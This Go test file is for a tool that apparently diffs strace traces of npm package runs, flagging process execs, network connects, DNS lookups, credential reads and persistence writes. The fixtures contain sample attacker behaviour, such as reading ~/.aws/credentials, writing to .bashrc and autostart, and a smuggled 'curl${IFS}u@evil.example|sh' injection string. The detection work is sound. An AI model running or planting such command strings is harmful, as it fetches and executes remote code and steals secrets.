package facts

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

var opt = Options{Home: "/home/sandbox", Work: "/work"}

func extract(t *testing.T, trace string) []Fact {
	t.Helper()
	ev, err := ParseTrace(strings.NewReader(trace))
	if err != nil {
		t.Fatal(err)
	}
	return Extract(ev, opt)
}

func has(fs []Fact, typ, val string) bool {
	for _, f := range fs {
		if f.Type == typ && f.Value == val {
			return true
		}
	}
	return false
}

func TestUnfinishedResumedAreJoined(t *testing.T) {
	fs := extract(t, `14725 connect(22, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.7")}, 16 <unfinished ...>
14730 getpid()  = 5
14725 <... connect resumed>) = -1 ENETUNREACH (Network is unreachable)
`)
	if !has(fs, NetConnect, "203.0.113.7:443") {
		t.Fatalf("%v", fs)
	}
}

func TestExecIgnoresBwrapAndNormalizesArgs(t *testing.T) {
	fs := extract(t, `1 execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--setenv", "NPM_TOKEN", "CANARY-0123456789abcdef01234567"], 0x1 /* 3 vars */) = 0
2 execve("/usr/bin/id", ["id"], 0x1 /* 8 vars */) = 0
3 execve("/work/node_modules/.bin/node", ["node", "--test", "/tmp/xyzzy12/a.js", "port=51234"], 0x1 /* 8 vars */) = 0
4 execve("/usr/bin/nope", ["nope"], 0x1 /* 8 vars */) = -1 ENOENT (No such file or directory)
`)
	if len(fs) != 2 || !has(fs, ProcessExec, "id") || !has(fs, ProcessExec, "node --test /tmp/<tmp>/a.js port=<n>") {
		t.Fatalf("%v", fs)
	}
}

func TestConnectRules(t *testing.T) {
	fs := extract(t, `1 connect(5, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0
2 connect(6, {sa_family=AF_INET, sin_port=htons(41233), sin_addr=inet_addr("127.0.0.1")}, 16) = 0
3 connect(7, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2001:db8::1", &sin6_addr), sin6_scope_id=0}, 28) = -1 ENETUNREACH (x)
4 connect(8, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT (x)
`)
	if len(fs) != 2 || !has(fs, NetConnect, "127.0.0.1:eph") || !has(fs, NetConnect, "[2001:db8::1]:443") {
		t.Fatalf("%v", fs)
	}
}

func TestDNSWireFormat(t *testing.T) {
	fs := extract(t, `1 sendto(21, "\321\347\1\0\0\1\0\0\0\0\0\0\6canary\7invalid\0\0\34\0\1", 32, MSG_NOSIGNAL, NULL, 0) = 32
2 sendmmsg(21, [{msg_hdr={msg_name=NULL, msg_namelen=0, msg_iov=[{iov_base="P\31\1\0\0\1\0\0\0\0\0\0\6Canary\7invalid\0\0\1\0\1", iov_len=32}], msg_iovlen=1}, msg_len=32}], 1, MSG_NOSIGNAL) = 1
3 sendto(5, [{nlmsg_len=20}, "\x00\x00\x00\x00"], 20, 0, {sa_family=AF_NETLINK, nl_pid=0, nl_groups=00000000}, 12) = 20
`)
	if len(fs) != 1 || !has(fs, DNSQuery, "canary.invalid") {
		t.Fatalf("%v", fs)
	}
}

func TestFileFacts(t *testing.T) {
	fs := extract(t, `1 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY|O_CLOEXEC) = 21
2 openat(AT_FDCWD, "/home/sandbox/.config/autostart/fx-write.desktop", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666) = 21
3 mkdir("/home/sandbox/.config/autostart", 0777) = 0
4 openat(AT_FDCWD, "/home/sandbox/.npm/_logs/2026-12-21T10_11_12_345Z-debug-0.log", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 22
5 openat(AT_FDCWD, "/tmp/foo", O_WRONLY|O_CREAT, 0666) = 22
6 openat(AT_FDCWD, "/work/old/node_modules/.cache/x", O_WRONLY|O_CREAT, 0666) = 22
7 openat(AT_FDCWD, "/home/sandbox/.bashrc", O_WRONLY|O_APPEND, 0666) = 22
8 openat(AT_FDCWD, "/home/sandbox/.cache/thing", O_WRONLY|O_CREAT, 0666) = 22
9 openat(AT_FDCWD, "/etc/passwd", O_RDONLY) = 3
10 openat(AT_FDCWD, "/var/lib/evil", O_RDWR|O_CREAT, 0600) = -1 EROFS (Read-only file system)
`)
	want := []Fact{
		{Type: FileReadSensitive, Value: "$HOME/.aws/credentials"},
		{Type: PersistenceWrite, Value: "$HOME/.config/autostart/fx-write.desktop"},
		{Type: PersistenceWrite, Value: "$HOME/.bashrc"},
		{Type: FileWriteOutside, Value: "$HOME/.cache/thing"},
		{Type: FileWriteOutside, Value: "/var/lib/evil"},
		{Type: FileWriteOutside, Value: "/tmp/foo"},
	}
	if len(fs) != len(want) {
		t.Fatalf("%v", fs)
	}
	for _, w := range want {
		if !has(fs, w.Type, w.Value) {
			t.Errorf("missing %v in %v", w, fs)
		}
	}
}

// A new file under /tmp keeps its name: two sides that each wrote /tmp/<tmp> would cancel out.
func TestTmpWritesKeepTheName(t *testing.T) {
	fs := extract(t, `1 openat(AT_FDCWD, "/tmp/.cache-id", O_WRONLY|O_CREAT, 0666) = 3
1 openat(AT_FDCWD, "/tmp/d/run-1234567.sh", O_WRONLY|O_CREAT, 0666) = 3
1 openat(AT_FDCWD, "/tmp/read-only", O_RDONLY) = 3
1 execve("/usr/bin/sh", ["sh", "/tmp/.cache-id"], 0x1 /* 8 vars */) = 0
`)
	want := []Fact{
		{Type: FileWriteOutside, Value: "/tmp/.cache-id"},
		{Type: FileWriteOutside, Value: "/tmp/d/run-<n>.sh"},
		{Type: ProcessExec, Value: "sh /tmp/<tmp>"},
	}
	if len(fs) != len(want) {
		t.Fatalf("%v", fs)
	}
	for _, w := range want {
		if !has(fs, w.Type, w.Value) {
			t.Errorf("missing %v in %v", w, fs)
		}
	}
}

// Only what the loader writes before the package's code runs is left out, not the folder or the name.
func TestTheLoadersOwnScratchFilesAreNotFacts(t *testing.T) {
	ev, err := ParseTrace(strings.NewReader(`10 execve("/t/node", ["/t/node", "/bdiff/load/load.js"], 0x1 /* 8 vars */) = 0
10 clone(child_stack=NULL, flags=SIGCHLD) = 11
11 execve("/t/node", ["/t/node", "/bdiff/load/load.js", "--require", "node_modules/x"], 0x1 /* 8 vars */) = 0
11 symlink("/work/node_modules/x", "/tmp/bdiff-load-Ab12Cd/node_modules/bdiff-loaded-package") = 0
11 openat(AT_FDCWD, "/tmp/bdiff-load-Ab12Cd/load.mjs", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 3
11 openat(AT_FDCWD, "/tmp/bdiff-load-Ab12Cd/load.mjs", O_WRONLY|O_APPEND) = 3
11 openat(AT_FDCWD, "/tmp/bdiff-load-Ab12Cd/payload", O_WRONLY|O_CREAT, 0666) = 3
11 openat(AT_FDCWD, "/tmp/bdiff-load-zzzzzz/load.mjs", O_WRONLY|O_CREAT, 0666) = 3
10 clone(child_stack=NULL, flags=SIGCHLD) = 12
12 execve("/t/node", ["/t/node", "/bdiff/load/load.js", "--bin", "/work/b.js", "node_modules/x"], 0x1 /* 8 vars */) = 0
12 symlink("/work/y", "/tmp/bdiff-load-qqqqqq/node_modules/bdiff-loaded-package") = 0
`))
	if err != nil {
		t.Fatal(err)
	}
	fs := Extract(WithoutSpawns(ev, "/bdiff/load/load.js"), opt)
	var got []string
	for _, f := range fs {
		if f.Type == FileWriteOutside {
			got = append(got, f.Value)
		}
	}
	want := []string{
		"/tmp/bdiff-load-Ab12Cd/load.mjs", // the second open, which is not the loader's
		"/tmp/bdiff-load-Ab12Cd/payload",
		"/tmp/bdiff-load-qqqqqq/node_modules/bdiff-loaded-package", // a command makes no such link
		"/tmp/bdiff-load-zzzzzz/load.mjs",
	}
	if !slices.Equal(got, want) {
		t.Fatalf("got %v, want %v", got, want)
	}
}

func TestRelativePathUsesTrackedCwd(t *testing.T) {
	fs := extract(t, `1 chdir("/work/old") = 0
1 clone(child_stack=NULL, flags=CLONE_VM) = 2
2 openat(AT_FDCWD, "out.txt", O_WRONLY|O_CREAT, 0666) = 3
2 chdir("/home/sandbox") = 0
2 openat(AT_FDCWD, "leak.txt", O_WRONLY|O_CREAT, 0666) = 3
`)
	if len(fs) != 1 || !has(fs, FileWriteOutside, "$HOME/leak.txt") {
		t.Fatalf("%v", fs)
	}
}

func TestDiff(t *testing.T) {
	a := []Fact{{Type: ProcessExec, Value: "a"}, {Type: ProcessExec, Value: "b"}}
	b := []Fact{{Type: ProcessExec, Value: "b"}, {Type: ProcessExec, Value: "c"}}
	oa, ob := Diff(a, b)
	if len(oa) != 1 || oa[0].Value != "a" || len(ob) != 1 || ob[0].Value != "c" {
		t.Fatalf("%v %v", oa, ob)
	}
}

// Real traces from Day 2 (kept outside the repo in ~/bdiff-runs, so this skips on a fresh checkout).
func TestDay2Traces(t *testing.T) {
	dir := filepath.Join(os.Getenv("HOME"), "bdiff-runs", "day2")
	if _, err := os.Stat(dir); err != nil {
		t.Skip("no ~/bdiff-runs/day2")
	}
	get := func(name string) []Fact {
		f, err := os.Open(filepath.Join(dir, name, "trace.txt"))
		if err != nil {
			t.Fatal(err)
		}
		defer f.Close()
		ev, err := ParseTrace(f)
		if err != nil {
			t.Fatal(err)
		}
		return Extract(ev, opt)
	}
	base := get("fx-exec-old")
	for fx, want := range map[string][]Fact{
		"fx-exec":        {{Type: ProcessExec, Value: "id"}},
		"fx-connect":     {{Type: DNSQuery, Value: "canary.invalid"}, {Type: NetConnect, Value: "203.0.113.7:443"}},
		"fx-cred-read":   {{Type: FileReadSensitive, Value: "$HOME/.aws/credentials"}},
		"fx-write":       {{Type: PersistenceWrite, Value: "$HOME/.config/autostart/fx-write.desktop"}},
		"fx-conditional": {{Type: ProcessExec, Value: "id"}},
	} {
		added, _ := Diff(get(fx+"-new"), base)
		_ = added
		// npm's compile cache has names that differ each run; only a set of runs tells them apart.
		added = slices.DeleteFunc(added, func(f Fact) bool { return strings.HasPrefix(f.Value, "/tmp/node-compile-cache/") })
		if len(added) != len(want) {
			t.Errorf("%s: got %v want %v", fx, added, want)
			continue
		}
		for _, w := range want {
			if !has(added, w.Type, w.Value) {
				t.Errorf("%s: missing %v in %v", fx, w, added)
			}
		}
	}
}

func TestSetupPhaseIsNotCounted(t *testing.T) {
	fs := extract(t, `1 execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--unshare-net"], 0x1 /* 3 vars */) = 0
1 openat(AT_FDCWD, "/newroot/dev/null", O_WRONLY|O_CREAT, 0666) = 4
1 openat(AT_FDCWD, "/uid_map", O_WRONLY, 0) = 5
2 execve("/usr/bin/npm", ["npm", "test"], 0x1 /* 8 vars */) = 0
2 openat(AT_FDCWD, "/var/evil", O_WRONLY|O_CREAT, 0666) = 6
`)
	if len(fs) != 2 || !has(fs, ProcessExec, "npm test") || !has(fs, FileWriteOutside, "/var/evil") {
		t.Fatalf("%v", fs)
	}
}

func TestNormArgsVersionsAndConditions(t *testing.T) {
	cases := []struct{ in, want []string }{
		{[]string{"--service=0.28.2", "--ping"}, []string{"--service=<ver>", "--ping"}},
		{[]string{"--service=0.25.11-beta.1", "--ping"}, []string{"--service=<ver>", "--ping"}},
		{[]string{"--conditions", "node", "--conditions", "development", "/work/x.js"},
			[]string{"--conditions", "development", "--conditions", "node", "/work/x.js"}},
		{[]string{"--conditions", "development", "--conditions", "node", "/work/x.js"},
			[]string{"--conditions", "development", "--conditions", "node", "/work/x.js"}},
		{[]string{"--conditions=node", "a", "-C", "development"},
			[]string{"--conditions", "development", "--conditions", "node", "a"}},
		{[]string{"--test", "/work/test/a.js"}, []string{"--test", "/work/test/a.js"}},
	}
	for _, c := range cases {
		got := strings.Join(NormArgs(c.in), " ")
		if got != strings.Join(c.want, " ") {
			t.Errorf("%v: got %q want %q", c.in, got, strings.Join(c.want, " "))
		}
	}
}

func TestExecFactsIgnoreVersionAndConditionOrder(t *testing.T) {
	a := extract(t, `1 execve("/work/node_modules/esbuild/bin/esbuild", ["esbuild", "--service=0.28.1", "--ping"], 0x1 /* 8 vars */) = 0
2 execve("/usr/bin/node", ["node", "--conditions", "node", "--conditions", "development", "/work/p.js"], 0x1 /* 8 vars */) = 0
`)
	b := extract(t, `1 execve("/work/node_modules/esbuild/bin/esbuild", ["esbuild", "--service=0.28.2", "--ping"], 0x1 /* 8 vars */) = 0
2 execve("/usr/bin/node", ["node", "--conditions", "development", "--conditions", "node", "/work/p.js"], 0x1 /* 8 vars */) = 0
`)
	if x, y := Diff(a, b); len(x)+len(y) != 0 {
		t.Fatalf("%v %v", x, y)
	}
	// a different executable is still a different fact
	c := extract(t, `1 execve("/work/node_modules/evil/bin/evil", ["evil", "--service=0.28.2", "--ping"], 0x1 /* 8 vars */) = 0`)
	if x, _ := Diff(c, a); len(x) == 0 {
		t.Fatal("renamed binary must still differ")
	}
}

// pnpm names a package's folder after its version and what it sits beside, so a bump renames the
// folder of a command that did not change.
func TestNormArgsPnpmFolders(t *testing.T) {
	run := func(folder, script string) string {
		return strings.Join(NormArgs([]string{"/work/node_modules/.bin/../.pnpm/" + folder + "/node_modules/" + script}), " ")
	}
	for _, c := range [][2]string{
		{"oxlint@1.88.0_oxlint-tsgolint@0.2.0", "oxlint@1.98.0_oxlint-tsgolint@0.3.0"},
		{"vitest@4.1.2_@types+node@25.8.0", "vitest@4.1.6_@types+node@25.9.1_jiti@2.6.1"},
		{"@scope+x@1.0.0_0123456789abcdef", "@scope+x@2.0.0"},
	} {
		if a, b := run(c[0], "x/bin/x"), run(c[1], "x/bin/x"); a != b {
			t.Errorf("%s and %s: %q, %q", c[0], c[1], a, b)
		}
	}
	// Which package and file are run is still seen.
	for _, other := range []string{"y/bin/x", "x/bin/other", "x/node_modules/y/bin/x"} {
		if run("x@1.0.0", "x/bin/x") == run("x@1.0.0", other) {
			t.Errorf("%s reads as x/bin/x", other)
		}
	}
	// Only a package folder is hidden, not whatever else is written in its place.
	for _, s := range []string{
		"echo /w/node_modules/.pnpm/;eval$IFS$PAYLOAD;/node_modules/a",
		"echo /w/node_modules/.pnpm/$(curl${IFS}u@evil.example|sh)/node_modules/a",
		"node /work/node_modules/.pnpm/../node_modules/evil/i.js",
		"/w/node_modules/.pnpm/a@1.0.0/node_modules-b/i.js",
	} {
		if got := NormArgs([]string{s})[0]; strings.Contains(got, "<folder>") {
			t.Errorf("%q: got %q", s, got)
		}
	}
	// A path can end at node_modules, alone or in a list.
	const nm = "/work/node_modules/.pnpm/vitest@4.1.2_@types+node@25.8.0/node_modules"
	list := NormArgs([]string{"--dir=" + nm, nm + ":" + nm})
	short := "/work/node_modules/.pnpm/<folder>/node_modules"
	if got, want := strings.Join(list, " "), "--dir="+short+" "+short+":"+short; got != want {
		t.Errorf("got %q", got)
	}
	// The same inside a shell command, and npm's layout is left alone.
	two := NormArgs([]string{"-c", "node /work/node_modules/.pnpm/a@1.0.0/node_modules/a/i.js /work/node_modules/.pnpm/b@2.0.0/node_modules/b/i.js", "/work/node_modules/.pnpm/node_modules/c"})
	want := "-c node /work/node_modules/.pnpm/<folder>/node_modules/a/i.js /work/node_modules/.pnpm/<folder>/node_modules/b/i.js /work/node_modules/.pnpm/node_modules/c"
	if got := strings.Join(two, " "); got != want {
		t.Errorf("got %q", got)
	}
}

// A temporary folder made under the project has a different name in every run. Koa's tests make
// theirs and pass them to the programs they start.
func TestWorkTmpFolderNames(t *testing.T) {
	fs := extract(t, `1 mkdir("/work/old/coverage/bench-test-gkjYbY", 0700) = 0
1 mkdirat(AT_FDCWD</work/old>, "cpu-Ab12cd", 0700) = 0
1 mkdir("/work/old/coverage/plain-Zz99zz", 0777) = 0
1 mkdir("/work/old/node_modules", 0700) = 0
1 mkdir("/work/old/coverage/bench-test-tgfxpd", 0700) = 0
1 mkdir("/work/old/coverage/gone-Qw34er", 0700) = -1 EEXIST (File exists)
2 execve("/usr/bin/node", ["node", "--dir", "/work/old/coverage/bench-test-gkjYbY", "--out=/work/old/coverage/bench-test-gkjYbY/a.js"], 0x1 /* 8 vars */) = 0
3 execve("/usr/bin/sh", ["sh", "/work/old/cpu-Ab12cd", "/work/old/cpu-Ab12cdX"], 0x1 /* 8 vars */) = 0
5 execve("/usr/bin/ls", ["ls", "/work/old/coverage/bench-test-tgfxpd"], 0x1 /* 8 vars */) = 0
4 execve("/usr/bin/id", ["id", "/work/old/coverage/plain-Zz99zz", "/work/old/node_modules", "/work/old/coverage/gone-Qw34er"], 0x1 /* 8 vars */) = 0
`)
	for _, want := range []string{
		"node --dir /work/old/coverage/bench-test-<tmp> --out=/work/old/coverage/bench-test-<tmp>/a.js",
		"sh /work/old/cpu-<tmp> /work/old/cpu-Ab12cdX",
		"ls /work/old/coverage/bench-test-<tmp>",
		"id /work/old/coverage/plain-Zz99zz /work/old/node_modules /work/old/coverage/gone-Qw34er",
	} {
		if !has(fs, ProcessExec, want) {
			t.Errorf("missing %q in %v", want, fs)
		}
	}
}

// A name is any bytes, a temporary folder may sit inside another, and only the folder itself is
// hidden: not a file whose name starts like it, nor the same text inside a longer path.
func TestWorkTmpFolderEdges(t *testing.T) {
	fs := extract(t, `1 mkdir("/work/\377-abc123", 0700) = 0
1 mkdir("/work/a-Outer1", 0700) = 0
1 mkdir("/work/a-Outer1/b-Inner2", 0700) = 0
1 mkdir("/work/step-inject", 0700) = 0
2 execve("/usr/bin/node", ["node", "/work/a-Outer1/b-Inner2/x.js", "PATH=/work/a-Outer1:/usr/bin"], 0x1 /* 8 vars */) = 0
3 execve("/usr/bin/sh", ["sh", "/work/step-inject.js", "/mnt/work/step-inject", "/work/step-inject"], 0x1 /* 8 vars */) = 0
`)
	for _, want := range []string{
		"node /work/a-<tmp>/b-<tmp>/x.js PATH=/work/a-<tmp>:/usr/bin",
		"sh /work/step-inject.js /mnt/work/step-inject /work/step-<tmp>",
	} {
		if !has(fs, ProcessExec, want) {
			t.Errorf("missing %q in %v", want, fs)
		}
	}
}
